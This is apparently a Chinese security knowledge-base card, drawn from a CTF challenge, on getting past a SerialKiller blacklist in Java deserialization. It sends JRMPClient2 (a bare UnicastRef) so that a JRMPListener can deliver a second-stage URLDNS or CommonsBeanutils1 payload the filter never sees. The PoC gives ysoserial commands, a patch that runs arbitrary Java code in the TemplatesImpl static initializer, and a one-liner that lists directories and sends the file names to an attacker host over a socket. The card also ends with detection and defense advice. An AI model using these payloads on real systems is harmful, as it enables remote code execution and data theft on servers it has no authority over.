---
id: web-java-deser-serialkiller-blacklist-jrmpclient2-unicastref-jrmplistener-cb1
title: SerialKiller 类名黑名单下用 JRMPClient2 直投 UnicastRef 绕过：外层只封 Registry 代理，JRMPListener 二次投递 URLDNS 验证 / CommonsBeanutils1 执行，TemplatesImpl 静态块改 code 前缀自定义 Java 代码外带
type: scenario
domain: web
path: web/java/deserialization
technique: serialkiller-blacklist-jrmpclient2-unicastref-jrmplistener-cb1-code-exfil
tags:
- java
- deserialization
- serialkiller
- blacklist-bypass
- jrmp
- unicastref
- jrmplistener
- urldns
- commons-beanutils
- templatesimpl
- secondary-deserialization
- socket-exfiltration
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1311
  verified_at: '2026-12-15T21:42:34+08:00'
  notes: 已对照原文全文与10张图核对：SerialKiller.conf.xml 黑名单 regexp（含 java\.rmi\.registry\.Registry$ 及 CommonsBeanutils1 等）与 JRMPClient2 payload（仅 UnicastRef/LiveRef、base64 投递 base64Info）、JRMPListener URLDNS 回连日志、dns.xnode.ga DNS 日志、IDEA 依赖 commons-beanutils 1.9.3/core 1.8.0、Gadgets.java 改 code 前缀均为原文内容；内层流经 StreamRemoteCall 自带 ObjectInputStream 不经过 SerialKiller 的说明为机制解释；未验证点：CommonsBeanutils1 code 前缀外带阶段原文未贴输出截图，payload 未复跑
url: /docs/web/java/deserialization/web-java-deser-serialkiller-blacklist-jrmpclient2-unicastref-jrmplistener-cb1/
draft: false
kb_aliases:
- SerialKiller 黑名单绕过
- JRMPClient2 绕过
- UnicastRef 绕过 SerialKiller
- JRMPListener URLDNS 验证
- CommonsBeanutils1 二次反序列化
- TemplatesImpl code 前缀模式
- ysoserial code 注入静态初始化
- 反序列化黑名单 JRMP 回连
---

## 一句话结论

反序列化入口把用户输入交给 SerialKiller（`resolveClass` 类名正则黑名单）时，黑名单里常见的 `java\.rmi\.registry\.Registry$` 规则只能拦掉经典 `JRMPClient` 的 Registry 动态代理；改用 `JRMPClient2`（payload 只序列化 `sun.rmi.server.UnicastRef`/`LiveRef`，不含代理接口）即可通过外层黑名单，目标反序列化时仍经 DGC 回连攻击者 `JRMPListener`，由 `StreamRemoteCall.executeCall` 内部的 JDK `ObjectInputStream` 反序列化第二阶段 payload——先用 `URLDNS` 从 DNS 日志确认打通，再用 `CommonsBeanutils1` 的 `TemplatesImpl` 执行；当直接执行命令不可用时，改 ysoserial 的 `Gadgets.java` 支持 `code:` 前缀，把 Translet 静态初始化器换成自定义 Java 代码（列目录/读文件 + Socket 外带）。

## 原理

- **SerialKiller 只过滤当前这条流**：SerialKiller 是开源 `ObjectInputStream` 子类，重写 `resolveClass` 按 `SerialKiller.conf.xml` 里的正则黑/白名单校验流中每个类名，命中即拒绝。原文入口 `new SerialKiller(bais, serialKillerConf.getConfig()).readObject()` 后把结果强转 `UserInfo`。
- **原文黑名单内容**：XML 中列着多组 ysoserial 已知 gadget 类名正则——BeanShell（`bsh.XThis$`/`bsh.Interpreter$`）、C3P0、CommonsBeanutils1（`org.apache.commons.beanutils.BeanComparator$`）、CommonsCollections 1/3/5/6 与 2/4 的 Transformer/`TransformingComparator` 系、FileUpload1、Groovy、Hibernate1/2、JBossInterceptors1/JavassistWeld1，以及 `<!-- ysoserial's JRMPClient payload --> <regexp>java\.rmi\.registry\.Registry$</regexp>`。
- **经典 JRMPClient 被拦**：`JRMPClient` payload 是 `RemoteObjectInvocationHandler` + 实现 `java.rmi.registry.Registry` 的动态代理，序列化流里出现 `java.rmi.registry.Registry` 接口名 → 命中该正则，外层即被拒。
- **JRMPClient2 为何能过**：`JRMPClient2`（原文所用修改版 ysoserial 中的 payload，等价于把 `JRMPClient` 的构造简化）不再建 `RemoteObjectInvocationHandler` 和 `Registry` 代理，直接返回 `new UnicastRef(new LiveRef(new ObjID(...), new TCPEndpoint(host, port), false))`。流里只有 `sun.rmi.server.UnicastRef`、`sun.rmi.transport.LiveRef` 等，没有 `java.rmi.registry.Registry` 代理接口 → 外层黑名单正则不命中，反序列化照常进行。
- **回连与二次反序列化**：反序列化 `UnicastRef` 时 `readExternal → LiveRef.read → DGCClient.registerRefs → DGCImpl_Stub.dirty → StreamRemoteCall.executeCall` 向 `TCPEndpoint` 发起 DGC 连接。`StreamRemoteCall.executeCall` 读服务端返回时用 JDK 自己的 `ObjectInputStream`（`in.readObject()`），**这条内层流不经过 SerialKiller 的 `resolveClass`**——所以内层阶段（URLDNS / CommonsBeanutils1）的类名完全不受黑名单约束。黑名单只是「只作用于当前这一条流」的过滤器，任何能在反序列化期另起 `ObjectInputStream` 或让目标回连再收对象的手法都能把 payload 搬到过滤器之外。
- **URLDNS 验证**：`JRMPListener 9997 URLDNS "http://dns.xnode.ga"`；JRMPListener 对目标的 DGC 请求返回 URLDNS 对象，目标反序列化时 `HashMap` 对 URL 的 hashCode 触发 DNS 解析，DNS 日志出现 `dns.xnode.ga` 即证明内层反序列化成功（原文 listener 日志：`Have connection from /116.85.48.104:...`、`Is DGC call for [[0:0:0, ...]]`、`Sending return with payload for obj [0:0:0, 2]`，随后 DNS 日志出现两条 `dns.xnode.ga`）。
- **执行阶段**：目标依赖里有 `commons-beanutils:1.9.3`（与 `commons-beanutils-core:1.8.0`，原文 IDEA External Libraries 截图），故用 `CommonsBeanutils1`。原文称「题目中还无法直接执行命令」，于是改 `src/main/java/ysoserial/payloads/util/Gadgets.java` 的 `createTemplatesImpl`：command 以 `code:` 开头时不再包成 `Runtime.getRuntime().exec(...)`，而是把 `code:` 后的 Java 代码直接 `clazz.makeClassInitializer().insertAfter(cmd)` 注入 Translet 的静态初始化块——payload 里执行的是任意 Java 代码。
- **外带**：`code:` 代码里用 `java.io.File("/")` 的 `listFiles()` 遍历文件名、`new java.net.Socket(attacker, 9998)` 的 `getOutputStream().write(...)` 逐条写回；读文件用 `FileInputStream(file)` 逐字节写入同一 Socket。

## 触发条件

- 反序列化入口使用 SerialKiller（或任何在 `resolveClass` 层按类名正则做黑/白名单的 `ObjectInputStream` 子类），且黑名单只收录 `java.rmi.registry.Registry` 这类 JRMPClient 代理接口、未覆盖 `UnicastRef`/`LiveRef` 等 RMI 引用类。
- 目标可出网连接攻击者监听的 JRMP 端口。
- 目标 classpath 有所选内层 gadget 的依赖（原文 commons-beanutils 1.9.3 → CommonsBeanutils1；URLDNS 仅用 JDK 类）。
- `code:` 模式需修改 ysoserial 源码重打包后生成 payload。
- 仅限授权测试。

## 利用步骤

1. 确认入口用 SerialKiller，读其 conf/xml 黑名单：看有没有 `java.rmi.registry.Registry`（拦经典 JRMPClient），以及是否漏掉 `UnicastRef` 等。
2. 生成 JRMPClient2 的 base64（修改版 ysoserial 需先按前述改法加入 JRMPClient2 payload 并 `mvn clean package -DskipTests`）：`java -jar ysoserial-0.0.6-SNAPSHOT-all.jar JRMPClient2 "<attacker>:9997" | base64`。
3. 起 `JRMPListener 9997 URLDNS "http://dns.xnode.ga"`，把 base64 作为入口参数（原文 `base64Info`）POST；listener 出现 `Have connection from <target>` / `Is DGC call ...` / `Sending return with payload`，DNS 日志出现 `dns.xnode.ga` → 内层反序列化成功。
4. 改 `Gadgets.java` 的 `createTemplatesImpl` 支持 `code:` 前缀。
5. 用 `CommonsBeanutils1 'code:<Java 代码>'` 生成第二阶段 payload，起 `JRMPListener 9997`，投递后 `code:` 代码列目录 / 读 flag 文件并用 Socket 发回攻击者 9998 端口。

## PoC

```text
# 1) 外层 payload：JRMPClient2（仅 UnicastRef，无 Registry 代理）base64 后作为 base64Info 参数投递
java -jar ysoserial-0.0.6-SNAPSHOT-all.jar JRMPClient2 "<attacker_ip>:9997" | base64

# 2) JRMPListener：内层用 URLDNS 验证（JDK 类，不需要目标额外依赖）
java -cp ysoserial-0.0.6-SNAPSHOT-all.jar ysoserial.exploit.JRMPListener 9997 URLDNS "http://dns.xnode.ga"
# 目标侧日志：Have connection from <target> / Is DGC call for [[0:0:0, ...]]
#            Sending return with payload for obj [0:0:0, 2]
# DNS 日志出现 dns.xnode.ga → 内层反序列化成功

# 3) 修改 src/main/java/ysoserial/payloads/util/Gadgets.java（createTemplatesImpl）支持 code: 前缀：
#    if(!command.startsWith("code:")) { cmd = "java.lang.Runtime.getRuntime().exec(...)"; }
#    else { cmd = command.substring(5); }
#    clazz.makeClassInitializer().insertAfter(cmd);

# 4) CommonsBeanutils1 + code: 外带（列目录并发到 9998；读文件同理用 FileInputStream + Socket）
java -cp ysoserial-0.0.6-SNAPSHOT-all.jar ysoserial.exploit.JRMPListener 9997 CommonsBeanutils1 \
 'code:java.io.File file=new java.io.File("/");java.io.File[] fs=file.listFiles();java.net.Socket s=new java.net.Socket("<attacker_ip>",9998);for(int i=0;i<fs.length;i++){java.io.OutputStream out=s.getOutputStream();out.write(fs[i].getName().getBytes());out.write("\n".getBytes());}s.close();'
```

## 变体与关联

- 变体：黑名单若把 `UnicastRef`/`RemoteObjectInvocationHandler` 也封了，可换 RemoteObject 其他子类 Stub 承载，或用 StreamMessageImpl 包裹后再走 JRMP（见关联卡）；内层 gadget 按目标 classpath 换（URLDNS 仅验证，CommonsBeanutils1 执行）。
- 变体：`code:` 模式让 `TemplatesImpl` 的 Translet 静态初始化块执行任意 Java 代码而不只是 `Runtime.getRuntime().exec`，适合不能直接执行命令/无回显时做文件读取与 Socket 外带。
- 关联：[[web-java-deser-serialkiller-blacklist-cc7-invoker-rmiconnector-secondary]]（同为 SerialKiller 黑名单绕过，走 CC7+RMIConnector `/stub/` 二次反序列化）、[[web-java-deser-serialkiller-whitelist-business-proxy-mysql-autodeserialize]]（SerialKiller 白名单绕过）、[[web-java-deser-jrmpclient-unicastref-jackson1]]（JRMPClient UnicastRef 通用投递）、[[web-java-rmi-remoteobject-subclass-unicastref-blacklist-bypass]]（UnicastRef 被黑名单封禁后的 Stub 载体）、[[web-java-component-weblogic-cve-2018-2628-resolveproxyclass-bypass]]（同样用「不走 Registry 代理」避开过滤）。

## 检测与防御

- 检测：入口请求参数（如 `base64Info`）解码后以 `rO0AB` 开头；Web/Java 进程向外部非常见端口发起 JRMP/DGC 出站连接；DNS 监控出现内部主机对可疑域名的解析；SerialKiller 对 `java.rmi.registry.Registry` 的拦截告警（被 UnicastRef 绕过时不会有此告警，需补出站检测）。
- 防御：SerialKiller 黑名单/白名单补上 `sun.rmi.server.UnicastRef`、`sun.rmi.transport.LiveRef`、`RemoteObjectInvocationHandler` 等 RMI 引用类；用 JEP 290 全局 `jdk.serialFilter` 或同时覆写 `resolveClass` + `resolveProxyClass`；反序列化入口前置真正的 allowlist 而非黑名单；限制应用服务器出网；及时升级组件。
